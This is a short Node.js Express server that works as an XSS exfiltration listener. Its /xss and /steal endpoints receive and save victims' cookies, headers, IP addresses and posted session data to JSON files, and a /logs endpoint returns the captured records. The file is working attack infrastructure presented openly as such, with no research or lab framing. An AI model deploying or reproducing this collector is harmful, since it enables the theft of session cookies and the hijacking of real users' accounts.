const express = require('express');
const app = express();
const fs = require('fs');
const path = require('path');

app.use(express.json({ limit: '10mb' }));
app.use(express.urlencoded({ extended: true, limit: '10mb' }));

const logsDir = './logs';
if (!fs.existsSync(logsDir)) fs.mkdirSync(logsDir);

app.post('/xss', (req, res) => {
    const timestamp = new Date().toISOString();
    const data = {
        timestamp, headers: req.headers, body: req.body,
        cookies: req.headers.cookie, userAgent: req.headers['user-agent'],
        ip: req.ip, fullUrl: req.originalUrl
    };
    
    const filename = `xss_${Date.now()}.json`;
    fs.writeFileSync(path.join(logsDir, filename), JSON.stringify(data, null, 2));
    
    console.log(`[XSS HIT] ${timestamp}`);
    res.send('OK');
});

app.post('/steal', (req, res) => {
    const timestamp = new Date().toISOString();
    const data = { timestamp, ...req.body, headers: req.headers, ip: req.ip };
    
    const filename = `steal_${Date.now()}.json`;
    fs.writeFileSync(path.join(logsDir, filename), JSON.stringify(data, null, 2));
    
    console.log(`[SESSION STOLEN] ${timestamp}`);
    res.send('OK');
});

app.get('/logs', (req, res) => {
    const files = fs.readdirSync(logsDir)
        .filter(f => f.endsWith('.json')).sort().reverse().slice(0, 20);
    
    const logs = files.map(f => {
        try {
            return JSON.parse(fs.readFileSync(path.join(logsDir, f)));
        } catch { return null; }
    }).filter(Boolean);
    
    res.json(logs);
});

const port = process.env.PORT || 3000;
app.listen(port, () => {
    console.log(`XSS Listener on port ${port}`);
});
